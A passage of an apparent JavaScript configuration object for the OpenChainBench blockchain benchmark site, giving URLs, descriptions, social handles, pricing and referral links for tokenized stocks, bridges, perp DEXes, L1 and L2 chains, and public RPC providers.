    url: "https://www.amazon.com",
    description:
      "Amazon tokenized equity measured across issuers on the RWA benchmarks: Robinhood's token on Robinhood Chain (Uniswap v4 vs USDG) and Backed's xStock on Solana (Jupiter executable mid vs USDC), each tracked live against the real market price.",
  },
  spy: {
    url: "https://www.ssga.com",
    description:
      "SPDR S&P 500 ETF (State Street) tokenized equity measured across issuers on the RWA benchmarks: Robinhood's token on Robinhood Chain (Uniswap v4 vs USDG) and Backed's xStock on Solana (Jupiter executable mid vs USDC), each tracked live against the real market price.",
  },
  mu: {
    url: "https://www.micron.com",
    description:
      "Micron Technology tokenized equity issued by Robinhood on Robinhood Chain (contract 0xfF080c8ce2E5feadaCa0Da81314Ae59D232d4afD), trading against USDG on Uniswap v4 around the clock. OpenChainBench measures its live price deviation from the real market on the tokenized stock peg benchmark.",
  },
  hood: {
    url: "https://robinhood.com",
    description:
      "Robinhood Markets tokenized equity, issued by Backed as HOODx on Solana. Notably absent from Robinhood's own chain: the only onchain HOOD is third party. Tracked live against the Nasdaq price on the xStocks peg benchmark.",
  },
  qqq: {
    url: "https://www.invesco.com",
    description:
      "Invesco QQQ Nasdaq 100 ETF, tokenized by Backed as QQQx on Solana. Tracked live against the real ETF price on the xStocks peg benchmark.",
  },
  coin: {
    url: "https://www.coinbase.com",
    description:
      "Coinbase tokenized equity, issued by Backed as COINx on Solana, a crypto exchange's stock trading on a blockchain. Tracked live against the Nasdaq price on the xStocks peg benchmark.",
  },
  "orca-solana": {
    url: "https://www.orca.so",
    description:
      "Orca is Solana's concentrated liquidity DEX. Its USDY/USDC whirlpool is the deepest genuine venue for Ondo's tokenized treasury and the market leg of the USDY NAV basis benchmark.",
  },
  "jupiter-solana": {
    url: "https://jup.ag",
    description:
      "Jupiter's best open route for selling USDY into USDC on Solana, quoted through its public API. Its executable price is measured against the redemption price Ondo publishes on-chain on the USDY NAV basis benchmark.",
  },
  slash: {
    url: "https://slash.trade",
    description:
      "Slash is a Telegram trading bot for Hyperliquid perps, routing user orders via its builder code and collecting builder fees. Tracked live on the Hyperliquid frontends leaderboard.",
  },
  topdog: {
    url: "https://t.me/topdog_trade_bot",
    description:
      "TopDog is a Telegram-native social trading bot on Hyperliquid, tagline 'Never Trade Alone', built around copying and coordinating around active traders. Routes orders via its builder code.",
  },
  "markets-mobile": {
    url: "https://markets.xyz",
    description:
      "Markets by Kinetiq is a mobile-first Hyperliquid frontend focused on clean UX for perp trading on iOS and Android. Routes flow through its builder code and appears on the Hyperliquid frontends leaderboard.",
  },
  bloxroute: {
    url: "https://bloxroute.com",
    description:
      "bloXroute Labs runs a low-latency blockchain distribution network for traders and validators. Its free Protect RPC routes Ethereum and BSC transactions away from the public mempool, and its Solana relay competes on transaction landing.",
    twitter: "@bloXrouteLabs",
  },
  "0slot": {
    url: "https://0slot.trade",
    description:
      "Solana transaction landing service. SWQoS-based premium sender with globally distributed endpoints (Frankfurt, Amsterdam, NY, Tokyo, LA) and tip-based prioritization.",
    twitter: "@0slot_trade",
  },
  nextblock: {
    url: "https://nextblock.io",
    description:
      "Solana transaction landing service. SWQoS sender backed by a large stake pool, plus a TX Stream API for low-latency mempool-style transaction feeds.",
    twitter: "@nextblock_sol",
  },
  astralane: {
    url: "https://astralane.io",
    description:
      "Solana transaction landing service. Iris sender uses validator co-location and leader-schedule-aware routing for p90 sub-slot latency on high-frequency workloads.",
    twitter: "@Astralaneio",
  },
  solanavibestation: {
    url: "https://solanavibestation.com",
    description:
      "Solana transaction landing service. Lightspeed sender routes through SVS's own ~101K SOL validator pool with co-located bare-metal infra in Atlanta and Amsterdam.",
    twitter: "@solvibestation",
  },

  // ─── Bridges ──────────────────────────────────────────────────
  relay: {
    url: "https://relay.link",
    description:
      "Cross-chain intent network from Reservoir. Users sign an intent, relayers compete to fill on the destination, settlement is typically sub-30 seconds.",
    twitter: "@RelayProtocol",
  },
  lifi: {
    url: "https://li.fi",
    description:
      "Cross-chain bridge and DEX aggregator. Routes swaps across bridges and liquidity sources via a single API, with EVM and Solana support.",
    twitter: "@lifiprotocol",
  },
  debridge: {
    url: "https://debridge.com",
    description:
      "Cross-chain intent protocol using the DLN solver network. Liquidity is filled by solvers on the destination chain, no wrapped assets or LP pools.",
    twitter: "@deBridgeFinance",
  },
  across: {
    url: "https://across.to",
    description:
      "Optimistic cross-chain bridge by Risk Labs. Intents are filled by relayers who front liquidity on the destination, repaid from a canonical hub pool. Settlement is typically sub-30 seconds on liquid corridors.",
    twitter: "@AcrossProtocol",
    docs: "https://docs.across.to",
  },
  squid: {
    url: "https://squidrouter.com",
    description:
      "Cross-chain swap and liquidity routing built on Axelar. The Squid Router API sources routes across EVM chains via Axelar GMP, covering swaps and bridges in a single call.",
    twitter: "@squidrouter",
    docs: "https://docs.squidrouter.com",
  },
  socket: {
    url: "https://socket.tech",
    description:
      "Cross-chain interoperability protocol and bridge aggregator. The Socket API routes bridging and swap transactions across major EVM chains via underlying bridges including Across, Stargate, and CCTP.",
    twitter: "@SocketDotTech",
    docs: "https://docs.socket.tech",
  },
  "near-intents": {
    url: "https://near-intents.org",
    description:
      "Cross-chain intent layer from NEAR Protocol. The 1Click API runs a solver auction bus, signed quotes are settled by the winning market maker. Quote latency reflects bid arrival, not route search across LPs.",
    twitter: "@NEARProtocol",
    longDescription:
      "Near Intents abstracts cross-chain transfers behind a single solver auction. The client submits an intent (source asset, destination asset, amount, recipient) and a 1Click coordinator polls a pool of market makers for sealed bids. The winning bid is returned as a signed quote that the client can execute by sending funds to a one-time deposit address. Asset coverage is NEP-141 wrapped on the NEAR omni-bridge for EVM and SVM chains, with HyperCore as a destination-only target.",
    docs: "https://docs.near-intents.org",
  },

  // ─── Perp DEX ─────────────────────────────────────────────────
  validationcloud: {
    url: "https://www.validationcloud.io",
    description:
      "Node API provider with keyed endpoints on Ethereum, Base, Arbitrum, Polygon, Robinhood Chain and Arc, plus staking and data products. Probed in the private cohort on the chain RPC pages. Its RPC product is a sliding pay-as-you-go band on monthly Compute Units with no subscription and, by policy, no rate limits.",
    twitter: "@ValidationCloud",
    pricing:
      "First 50M CU/mo free, then $0.50 per million falling to $0.35 above a billion. Whether the bands are marginal or apply to the total is not published.",
    docs: "https://docs.validationcloud.io",
  },
  lighter: {
    url: "https://lighter.xyz",
    referralUrl: "https://app.lighter.xyz/?referral=777340CR&source=openchainbench",
    description:
      "Onchain perp DEX with a fully onchain orderbook on a zkSync rollup. ZK proofs verify matching, no off-chain sequencer for trade execution.",
    twitter: "@Lighter_xyz",
  },
  hyperliquid: {
    url: "https://hyperliquid.xyz",
    referralUrl: "https://app.hyperliquid.xyz/join/OPENCHAINBENCH",
    description:
      "Onchain perp DEX on the Hyperliquid L1. Fully onchain orderbook with sub-second matching, no off-chain matching engine.",
    twitter: "@HyperliquidX",
  },
  dydx: {
    url: "https://dydx.trade",
    description:
      "Perp DEX on the dYdX Chain, a Cosmos SDK appchain. Orderbook with off-chain matching and onchain settlement, validators propagate orders via the mempool.",
    twitter: "@dYdX",
  },
  gmx: {
    url: "https://gmx.io",
    description:
      "Perp DEX on Arbitrum and Avalanche. Pool-based execution against GLP and GM vaults, oracle-priced trades with no orderbook.",
    twitter: "@GMX_IO",
  },
  gains: {
    url: "https://gains.trade",
    description:
      "Perp DEX on Polygon, Arbitrum, Base and Solana. Pool-based execution against the gToken vaults, oracle-priced trades with synthetic leverage.",
    twitter: "@GainsNetwork_io",
    referralUrl: "https://gains.trade/trading?ref=openchainbench",
  },

  // ─── Wallet labels / explorers ────────────────────────────────
  blockscout: {
    url: "https://www.blockscout.com",
    description:
      "Open-source multi-chain EVM block explorer. Exposes address tags and public labels through its REST and JSON-RPC APIs.",
    twitter: "@blockscoutcom",
  },
  oli: {
    url: "https://www.openlabelsinitiative.org",
    description:
      "Open Labels Initiative, a community standard and shared dataset for EVM address labels. Distributes labels via GitHub and a public API.",
    twitter: "@open_labels",
  },
  tonapi: {
    url: "https://tonapi.io",
    description:
      "REST API for the Gram (TON) blockchain. Returns account metadata, known entity names, and address book labels for Gram wallets.",
    twitter: "@tonapi_io",
  },
  stellarexpert: {
    url: "https://stellar.expert",
    description:
      "Block explorer for the Stellar network. Provides a directory API of curated account labels, anchors, and known issuers.",
    twitter: "@stellarexpert",
  },
  xrpscan: {
    url: "https://xrpscan.com",
    description:
      "Block explorer for the XRP Ledger. Offers a public REST API with account info and known wallet names via its names endpoint.",
    twitter: "@xrpscan",
  },
  walletexplorer: {
    url: "https://www.walletexplorer.com",
    description:
      "Bitcoin address clusterer and labeler. Tracks exchange deposit clusters, mixers, and known services since 2013.",
  },

  // ─── L1 chains ────────────────────────────────────────────────
  bnb: {
    url: "https://www.bnbchain.org",
    description:
      "Proof-of-Staked-Authority L1 with 21 active validators rotating per epoch. Probabilistic finality reached after roughly 2 blocks. Block time around 3 seconds.",
    twitter: "@BNBCHAIN",
  },
  avalanche: {
    url: "https://www.avalanche.com",
    description:
      "Primary Network runs the Snowman BFT consensus derived from Snow protocols. Sub-second deterministic finality with no chain reorganizations.",
    twitter: "@avax",
  },
  sui: {
    url: "https://sui.io",
    description:
      "Move-based L1 using Mysticeti BFT consensus over a DAG. Owned-object transactions bypass consensus via Fast Path. Deterministic finality under one second.",
    twitter: "@SuiNetwork",
  },
  gram: {
    url: "https://ton.org",
    description:
      "Gram (formerly Toncoin, ticker renamed to GRAM in June 2026). BFT Proof-of-Stake L1 with a sharded masterchain and workchain architecture. Deterministic finality within a few seconds. Block time near 5 seconds.",
    twitter: "@ton_blockchain",
  },
  nano: {
    url: "https://nano.org",
    description:
      "Feeless block-lattice L1 where each account has its own chain and each block is confirmed on its own once representatives holding 67% of online voting weight have voted for it.",
    twitter: "@nano",
  },
  algorand: {
    url: "https://algorand.co",
    description:
      "Pure proof-of-stake L1 where a randomly selected committee agrees on each block, so a block is final as soon as it is committed, with rounds of roughly 3 seconds.",
    twitter: "@Algorand",
  },
  aptos: {
    url: "https://aptosfoundation.org",
    description:
      "Move-based L1 running a pipelined BFT consensus with sub-second blocks; a committed transaction is final.",
    twitter: "@Aptos",
  },
  near: {
    url: "https://near.org",
    description:
      "Sharded proof-of-stake L1 (Nightshade) with roughly one-second blocks; a block is final once a supermajority of stake has endorsed its successors.",
    twitter: "@NEARProtocol",
  },
  somnia: {
    url: "https://somnia.network",
    description:
      "EVM-compatible proof-of-stake L1 built for high throughput, where each validator produces its own data chain and a consensus chain orders them.",
    twitter: "@Somnia_Network",
  },
  icp: {
    url: "https://internetcomputer.org",
    description:
      "The Internet Computer: subnets of nodes run canister smart contracts and sign state with chain-key cryptography; ICP pays ledger fees and is converted into cycles for compute.",
    twitter: "@dfinity",
  },
  sei: {
    url: "https://sei.io",
    description:
      "Proof-of-stake L1 with a parallelized EVM, built on the Cosmos SDK with single-slot BFT finality.",
    twitter: "@SeiNetwork",
  },
  cronos: {
    url: "https://cronos.org",
    description:
      "EVM chain built on the Cosmos SDK with CometBFT consensus, so a committed block is final; part of the Crypto.com ecosystem.",
    twitter: "@cronos_chain",
  },
  kaia: {
    url: "https://kaia.io",
    description:
      "EVM-compatible L1 formed from the merger of Klaytn and Finschia, using Istanbul BFT consensus with immediate finality and one-second blocks.",
    twitter: "@KaiaChain",
  },
  stellar: {
    url: "https://stellar.org",
    description:
      "Federated Byzantine Agreement via the Stellar Consensus Protocol with quorum slices. Deterministic finality per ledger close, roughly every 5 seconds.",
    twitter: "@StellarOrg",
  },
  solana: {
    url: "https://solana.com",
    description:
      "Proof-of-History sequencing combined with Tower BFT consensus. Probabilistic finality at 32 confirmed slots. Slot time around 400 milliseconds.",
    twitter: "@solana",
  },
  tron: {
    url: "https://tron.network",
    description:
      "DPoS L1 with 27 elected Super Representatives. 3-second block times and deterministic finality after about 19 confirmations.",
    twitter: "@trondao",
  },
  ethereum: {
    url: "https://ethereum.org",
    description:
      "PoS chain using Gasper (Casper FFG plus LMD-GHOST). 12-second slots with deterministic finality every two epochs, roughly 12.8 minutes.",
    twitter: "@ethereum",
  },
  cardano: {
    url: "https://cardano.org",
    description:
      "Ouroboros Praos PoS with 20-second slots and 1 block per 20 seconds on average. Probabilistic finality after about 2,160 blocks (k parameter).",
    twitter: "@Cardano",
  },
  litecoin: {
    url: "https://litecoin.org",
    description:
      "PoW chain with 2.5-minute block times and Scrypt mining. UTXO model inherited from Bitcoin with subsidy halvings every 840,000 blocks.",
    twitter: "@litecoin",
  },
  monero: {
    url: "https://www.getmonero.org",
    description:
      "Privacy-focused PoW chain using RandomX, tuned for CPU mining. 2-minute block times with ring signatures of size 16 and stealth addresses by default.",
    twitter: "@monero",
  },

  // ─── Cosmos chains (token-deployment-cost bench) ──────────────
  osmosis: {
    url: "https://osmosis.zone",
    description:
      "Cosmos SDK appchain and the largest IBC-connected DEX. CometBFT consensus with deterministic finality per block, around 6-second block time. TokenFactory module exposes MsgCreateDenom with denom_creation_fee currently set to an empty list, so creating a new denom costs only gas.",
    twitter: "@osmosiszone",
  },
  injective: {
    url: "https://injective.com",
    description:
      "Cosmos SDK L1 with a native onchain orderbook and EVM compatibility layer. CometBFT consensus, sub-second block time, deterministic finality per block. TokenFactory MsgCreateDenom carries a flat 0.1 INJ governance fee on top of gas.",
    twitter: "@injective",
  },
  neutron: {
    url: "https://www.neutron.org",
    description:
      "CosmWasm smart-contract chain secured by Cosmos Hub via Interchain Security. CometBFT consensus with deterministic finality per block, around 2-second block time. TokenFactory denom_creation_fee is empty, so creating a new denom costs only gas.",
    twitter: "@Neutron_org",
  },

  // ─── Ethereum L2 rollups ──────────────────────────────────────
  arbitrum: {
    url: "https://arbitrum.io",
    description:
      "Optimistic rollup built on Nitro stack with a fast-finality sequencer. Sub-second block times (~250 ms) via a 250 ms default block interval, far below the 2 s OP Stack convention. 7-day fraud-proof window for L1 finality.",
    twitter: "@arbitrum",
  },
  optimism: {
    url: "https://www.optimism.io",
    description:
      "Optimistic rollup and the canonical OP Stack reference implementation. 2-second sequencer block time, 7-day fraud-proof window, anchored to Ethereum L1 via batch submissions to the Optimism Portal.",
    twitter: "@Optimism",
  },
  base: {
    url: "https://www.base.org",
    description:
      "Coinbase-operated optimistic rollup on the OP Stack. 2-second sequencer block time, shared bridge with Optimism via the OP Superchain, fastest-growing L2 by TVL since 2024.",
    twitter: "@base",
  },
  mantle: {
    url: "https://www.mantle.xyz",
    description:
      "Modular OP Stack fork using EigenDA for data availability rather than Ethereum calldata, cutting L1 anchoring cost. 2-second sequencer block time, MNT token for gas (ETH-pegged).",
    twitter: "@Mantle_Official",
  },
  linea: {
    url: "https://linea.build",
    description:
      "ConsenSys zkEVM rollup with a prover-bound block cadence. Idle periods batch into longer intervals (p50 around 3-6 s) while busy periods produce blocks closer to the nominal 2 s mark.",
    twitter: "@LineaBuild",
  },
  scroll: {
    url: "https://scroll.io",
    description:
      "Native bytecode-equivalent zkEVM rollup. Sequencer cadence is prover-bound: empty periods see longer gaps between blocks while busy minutes produce blocks at a sub-3-second rate.",
    twitter: "@Scroll_ZKP",
  },
  zksync: {
    url: "https://zksync.io",
    description:
      "Matter Labs' zk-rollup with the ZK Stack reference implementation and a custom LLVM-based VM (EraVM). Batched producer with variable block cadence (p50 ~3-6 s) tied to proof generation rather than fixed sequencer intervals.",
    twitter: "@zksync",
  },
  taiko: {
    url: "https://taiko.xyz",
    description:
      "Based rollup: Ethereum L1 validators sequence the L2 directly via Taiko Inbox contracts, no separate sequencer. Block time around 3 seconds. Fundamentally different trust model from the operator-sequenced rollups in the rest of the field.",
    twitter: "@taikoxyz",
  },

  // ─── Public RPC providers ─────────────────────────────────────
  parity: {
    url: "https://www.parity.io",
    description:
      "Parity Technologies is the primary implementation shop behind Polkadot and Substrate, and the operator of the reference public relay RPC at rpc.polkadot.io. Also builds the Polkadot-JS Apps UI, Kusama tooling, and enterprise Substrate deployments.",
    twitter: "@ParityTech",
  },
  "polkadot-official": {
    url: "https://rpc.polkadot.io",
    description:
      "Parity-operated Polkadot relay-chain public RPC endpoint (rpc.polkadot.io). Substrate JSON-RPC (chain_getHeader, state_getRuntimeVersion, system_health), keyless, rate-limited per IP. The reference endpoint any Polkadot integrator points at before wiring a dedicated node.",
    twitter: "@ParityTech",
  },
  "osmosis-official": {
    url: "https://rpc.osmosis.zone",
    description:
      "Osmosis Foundation-operated public Cosmos SDK RPC endpoint (rpc.osmosis.zone). Tendermint / CometBFT JSON-RPC (status, block, abci_query), keyless, rate-limited per IP. The reference endpoint Keplr and the Osmosis Frontier route through by default.",
    twitter: "@osmosiszone",
  },
  polkachu: {
    url: "https://polkachu.com",
    description:
      "Community-run Cosmos validator and public RPC network. Operates no-key Tendermint RPC endpoints across 40+ Cosmos SDK chains (osmosis-rpc.polkachu.com, cosmos-rpc.polkachu.com, etc.) with archive support on a paid tier.",
    twitter: "@Polkachu_com",
  },
  imperator: {
    url: "https://imperator.co",
    description:
      "Cosmos-native infrastructure provider with a strong IBC and Osmosis ecosystem focus. Runs no-key Tendermint RPC endpoints (rpc-osmosis.imperator.co) alongside its analytics and data products for Cosmos appchains.",
    twitter: "@imperatorco",
  },
  lavenderfive: {
    url: "https://lavenderfive.com",
    description:
      "Cosmos validator running multi-chain no-key RPC endpoints under rpc.lavenderfive.com/<chain> and lcd.lavenderfive.com/<chain>. Covers Osmosis, Cosmos Hub, Neutron, Injective and 20+ other Cosmos SDK chains.",
    twitter: "@LavenderFive",
  },
  "hyperliquid-official": {
    url: "https://hyperliquid.xyz",
    description:
      "Hyperliquid Labs's official public HyperEVM RPC endpoint (rpc.hyperliquid.xyz/evm). Standard EVM JSON-RPC (eth_blockNumber, eth_getBlockByNumber, eth_getBalance), keyless, rate-limited per IP. The reference endpoint HyperCore front-ends and Hyperliquid dashboards route through by default.",
    twitter: "@HyperliquidX",
  },
  stakely: {
    url: "https://stakely.io",
    description:
      "Non-custodial staking + infra provider running keyless public RPC endpoints across HyperEVM, Cosmos, Solana and 30+ chains. Founded 2019, EU-based, self-hosted validator fleet.",
    twitter: "@stakely_io",
  },
  purroofgroup: {
    url: "https://purroofgroup.com",
    description:
      "Community-operated Hyperliquid validator and public RPC (rpc.purroofgroup.com). One of the earliest independent HyperEVM RPC providers; keyless, community-maintained.",
    twitter: "@PurroofGroup",
  },
  hypurrscan: {
    url: "https://hypurrscan.io",
    description:
      "Community HyperEVM block explorer + public RPC gateway (rpc.hypurrscan.io). Indexed transaction search, contract verification, and a no-key HyperEVM JSON-RPC endpoint alongside the explorer UI.",
    twitter: "@hypurrscan",
  },
  trongrid: {
    url: "https://www.trongrid.io",
    description:
      "TRON Foundation's official public API gateway (api.trongrid.io). Serves both the native TRON REST API (wallet/getnowblock, wallet/triggersmartcontract) and an EVM-compatible JSON-RPC endpoint (/jsonrpc). Keyless with a free API-key tier for higher quotas. The reference endpoint every TronWeb/tronbox integrator points at first.",
    twitter: "@Trondao",
  },
  "injective-official": {
    url: "https://injective.com",
    description:
      "Injective Foundation-operated public Tendermint RPC (tm.injective.network). Cosmos SDK JSON-RPC (status, block, abci_query), keyless, rate-limited per IP. The reference endpoint every Injective wallet + orderbook integrator points at first.",
    twitter: "@injective",
  },
  "worldchain-official": {
    url: "https://world.org/world-chain",
    description:
      "Tools for Humanity / World Chain Foundation's official public RPC endpoint (worldchain-mainnet.g.alchemy.com/public, Alchemy-hosted on behalf of the chain). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@worldcoin",
  },
  "kaia-official": {
    url: "https://kaia.io",
    description:
      "Kaia Foundation's official public RPC (public-en.node.kaia.io). Standard EVM JSON-RPC, keyless, rate-limited per IP. The reference endpoint every Kaia dApp integrator points at first, formed from the Klaytn + Finschia merger in Aug 2024.",
    twitter: "@KaiaChain",
  },
  "ink-official": {
    url: "https://inkonchain.com",
    description:
      "Kraken's Ink Chain official public RPC (rpc-gel.inkonchain.com), operated by Gelato Network on behalf of Kraken. Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@inkonchain",
  },
  "ink-quicknode": {
    url: "https://inkonchain.com",
    description:
      "Kraken's Ink Chain second official public RPC (rpc-qnd.inkonchain.com), operated by Quicknode on behalf of Kraken. Standard EVM JSON-RPC, keyless, rate-limited per IP. Runs in parallel with the Gelato-backed endpoint as an active-active pair.",
    twitter: "@inkonchain",
  },
  "morph-quicknode": {
    url: "https://www.morphl2.io",
    description:
      "Morph Foundation's second public RPC (rpc-quicknode.morph.network), operated by Quicknode on behalf of the Morph team. Standard EVM JSON-RPC, keyless, rate-limited per IP. Runs in parallel with the official Morph endpoint as an active-active pair.",
    twitter: "@Morphl2",
  },
  "opbnb-official": {
    url: "https://opbnb.bnbchain.org",
    description:
      "BNB Chain team's official public opBNB RPC (opbnb-mainnet-rpc.bnbchain.org). Standard EVM JSON-RPC on the OP Stack rollup that settles onto BNB Chain (not Ethereum), keyless, rate-limited per IP.",
    twitter: "@BNBCHAIN",
  },
  "sei-official": {
    url: "https://www.sei.io",
    description:
      "Sei Labs' official public EVM RPC (evm-rpc.sei-apis.com) for the parallel-execution EVM layer on Sei's Cosmos SDK L1 (chain 1329). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@SeiNetwork",
  },
  "mode-official": {
    url: "https://mode.network",
    description:
      "Mode Labs' official public RPC (mainnet.mode.network) for the OP Stack L2 in the Base / Superchain ecosystem (chain 34443). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@modenetwork",
  },
  "ronin-official": {
    url: "https://roninchain.com",
    description:
      "Sky Mavis' official public Ronin RPC (api.roninchain.com/rpc) for the EVM gaming L1 (chain 2020) that hosts Axie Infinity, Pixels and a broader gaming stack. Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@Ronin_Network",
  },
  "immutable-official": {
    url: "https://www.immutable.com",
    description:
      "Immutable's official public zkEVM RPC (rpc.immutable.com) for the Polygon CDK zkEVM L2 dedicated to Web3 gaming (chain 13371). Standard EVM JSON-RPC, keyless, rate-limited per IP.",
    twitter: "@Immutable",
  },
  stakeme: {
    url: "https://stakeme.pro",
    description:
      "Stakeme is an independent validator operator running keyless public RPC endpoints for select L1s. Currently listed on OCB for Sei EVM (sei-evm-rpc.stakeme.pro).",
    twitter: "@stakeme_pro",
  },
  dwellir: {
    url: "https://www.dwellir.com",
    description:
      "Web3 Foundation grantee running production-grade Substrate infrastructure across globally distributed bare-metal servers. Keyless public gateways on Polkadot, Kusama and every major parachain, plus dedicated node service. Keyed RPC on 150+ networks billed one credit per response on every method, archive, debug and trace included.",
    twitter: "@dwellir",
    pricing:
      "Free 100,000 responses a day (no eth_getLogs, no trace), Developer $49 for 25M, Growth $299 for 150M, Scale $999 for 500M, overage $5, $3 and $2 per million. Unlimited Nodes from $119 a month for 25 RPS.",
    docs: "https://www.dwellir.com/docs",
  },
  blockmachine: {
    url: "https://blockmachine.io",
    referralUrl: "https://blockmachine.io/?referral=openchainbench",
    description:
      "RPC gateway built on Bittensor Subnet 19: independent node operators compete to serve each request and a validator layer checks responses against reference nodes. Eleven chains (Ethereum, Arbitrum, Base, BNB Chain, Optimism, Polygon, Scroll, Mantle, Arc, Robinhood Chain, Bittensor), one Request Unit budget shared across them, and only successful responses are billed.",
    twitter: "@blockmachine_io",
    pricing:
      "Free 10,000 Request Units a month with a key, plus a keyless endpoint at 60 RU a minute per IP. Standard $9 for 5M, Pro $25 for 20M, Business $125 for 100M, Business Plus $499 for 500M, Enterprise $999 for 1B, overage $5 down to $1 per million. 1 RU per call on most methods, archive included; 25 to 50 RU for debug and trace.",
    docs: "https://blockmachine.io/docs",
  },
  "monad-official": {
    url: "https://docs.monad.xyz",
    description:
      "Monad Foundation's primary public RPC (rpc.monad.xyz, Quicknode-backed, 25 rps). Four additional official mirrors run on Alchemy, Goldsky, Ankr and Foundation infrastructure.",
    twitter: "@monad_xyz",
  },
  "megaeth-official": {
    url: "https://docs.megaeth.com",
    description:
      "MegaETH's official public RPC (mainnet.megaeth.com). Compute-unit and bandwidth limited; WebSocket endpoint exposes the 10 ms mini-block realtime API.",
    twitter: "@megaeth_labs",
  },
  zan: {
    url: "https://zan.top",
    description:
      "Web3 node service from Ant Digital Technologies (zan.top). Its keyless public Starknet endpoint is the one measured on the Starknet RPC page.",
  },
  fluxrpc: {
    url: "https://fluxrpc.com",
    description:
      "Solana and Fogo RPC from the FluxBeam team, billed by bandwidth rather than per call, with WebSocket and Yellowstone gRPC. Endpoints in New York and Amsterdam. Measured in the private cohort of the Solana RPC page.",
  },
  holosol: {
    url: "https://holosol.xyz",
    description:
      "Multi-chain Solana and EVM JSON-RPC gateway billed per request via HTTP 402 (x402) USDC or prepaid session URLs, with bare-metal nodes in Chicago and Lithuania and automatic chunking for large getMultipleAccounts and eth_getLogs calls.",
    docs: "https://github.com/staccDOTsol/holosol-iaas",
  },
  thyme: {
    url: "https://gate.thymelabs.io",
    description:
      "Thyme Labs operates keyless public RPC on its own nodes with a 22-unit/s per-IP limit (one unit per call; eth_getLogs and eth_getBlockReceipts cost four), batches of up to 10 calls and no paid-provider fallback.",
    twitter: "@thymelabsio",
  },
  blockvectra: {
    url: "https://blockvectra.com",
    description:
      "RPC gateway with keyless public endpoints (3 requests per second per IP). Balances and contract state go back 1,000 blocks on most chains, and about 100 on Sonic, Gnosis and Mantle.",
  },
  willow: {
    url: "https://willow.tech",
    description:
      "Willow operates keyless public RPC at 5 requests a second per IP (bursts of 40), with no paid-provider fallback. Willow verifies every block before serving it, and the keyless path serves blocks, transactions, receipts, logs and their proofs, plus eth_getBalance up to 128 blocks back (a few reads a minute per IP); other state reads, gas and sends need a key.",
    docs: "https://docs.willow.tech",
    twitter: "@willow_protocol",
  },
  blockreq: {
    url: "https://blockreq.com",
    description:
      "Multi-chain RPC gateway with keyless public trial endpoints (5 requests per second per IP, no SLA). The public path serves the last 10,000 blocks on Ethereum, Base, BNB Chain and Optimism, and the last 1,024 on Arbitrum and Polygon; deeper history needs a key.",
    docs: "https://blockreq.com/docs",
    twitter: "@blockreq",
  },
  au: {
    url: "https://au.cc",
    description:
      "Flare and Songbird FTSO data provider and delegation service. Runs a keyless public Songbird RPC, measured on the Songbird RPC page.",
  },
  "iotex-official": {
    url: "https://iotex.io",
    description: "IoTeX's own Babel EVM gateway (babel-api.mainnet.iotex.io), measured on the IoTeX RPC page beside its .one mirror.",
  },
  onfinality: {
    url: "https://onfinality.io",
    description:
      "Multi-chain infrastructure provider. Public keyless endpoints on 80+ networks with generous daily limits, plus dedicated and API-key tiers.",
    twitter: "@OnFinality",
  },
  blockdaemon: {
    url: "https://www.blockdaemon.com",
    description:
      "Institutional node infrastructure across 50+ chains, normally key-gated. On Arc it also serves the keyless endpoint the chain's docs publish (rpc.blockdaemon.mainnet.arc.io), which is what this cohort measures.",
    twitter: "@BlockdaemonHQ",
  },
  quicknode: {
    url: "https://www.quicknode.com",
    referralUrl: "https://quicknode.com/signup?via=florent",
    description:
      "Keyed RPC infrastructure across 30+ chains. Endpoint-scoped API tokens; free and paid plans are served from the same shared fleet, dedicated clusters on higher tiers.",
    twitter: "@Quicknode",
  },
  thirdweb: {
    url: "https://thirdweb.com",
    description:
      "ThirdWeb operates a keyless public RPC gateway at `<chainid>.rpc.thirdweb.com` covering 2000+ EVM chains via chain-id routing. Free tier is rate-limited per IP with no signup; paid tiers unlock higher throughput and dedicated endpoints. Used keyless across 13 chains on the RPC latency cluster (arbitrum, ethereum, polygon, optimism, base, bnb, avalanche, linea, worldchain, kaia, ink, opbnb + more).",
    twitter: "@thirdweb",
  },
  gelato: {
    url: "https://gelato.cloud",
    description:
      "Gelato Network runs a rollup-as-a-service platform and operates RPC infrastructure for OP Stack + Arbitrum Orbit chains it hosts. On the RPC latency cluster it appears as the Kraken Ink chain's Gelato-backed official endpoint (`rpc-gel.inkonchain.com`), running active-active alongside the Quicknode-backed sibling.",
    twitter: "@gelatonetwork",
  },
  wormhole: {
    url: "https://wormhole.com",
    description:
      "Wormhole is a cross-chain messaging network. A network of 19 Guardian nodes observes events on source chains and signs VAAs (Verified Action Approvals) once source-chain finality is reached; 13-of-19 Guardian signatures constitute quorum. Any signed VAA can then be relayed to any destination chain Wormhole supports (30+ EVM, Solana, Sui, Aptos, Near, Cosmos SDK chains) to unlock the corresponding action.",
    twitter: "@wormhole",
  },
  layerzero: {
    url: "https://layerzero.network",
    description:
      "LayerZero is an omnichain messaging protocol built on a configurable Decentralized Verifier Network (DVN) stack. Applications choose which DVNs verify their messages and which Executor delivers them, so the security model is application-defined rather than fixed. Live on 100+ chains, powering Stargate, Radiant, Ethena and many other cross-chain applications.",
    twitter: "@LayerZero_Core",
  },
  hyperlane: {
    url: "https://hyperlane.xyz",
    description:
      "Hyperlane is a permissionless cross-chain messaging network. Anyone can deploy the Mailbox contract on a new chain and anyone can relay messages between them. Application security is expressed via an Interchain Security Module (ISM) the developer configures per lane. Deployed on 100+ EVM chains plus Solana, powering the Nexus liquidity network and many rollup-native apps.",
    twitter: "@hyperlane",
  },
  axelar: {
    url: "https://axelar.network",
    description:
      "Axelar is a cross-chain communication network built on a Cosmos-SDK chain plus validator-attested gateways on every supported destination. Its General Message Passing (GMP) API underpins Squid Router, Interchain Token Service (ITS) and the Interchain Amplifier. Bridges 60+ EVM chains and 20+ Cosmos chains through a proof-of-stake validator set that signs cross-chain calls.",
    twitter: "@axelar",
  },
  "chainlink-ccip": {
    url: "https://chain.link/cross-chain",
    description:
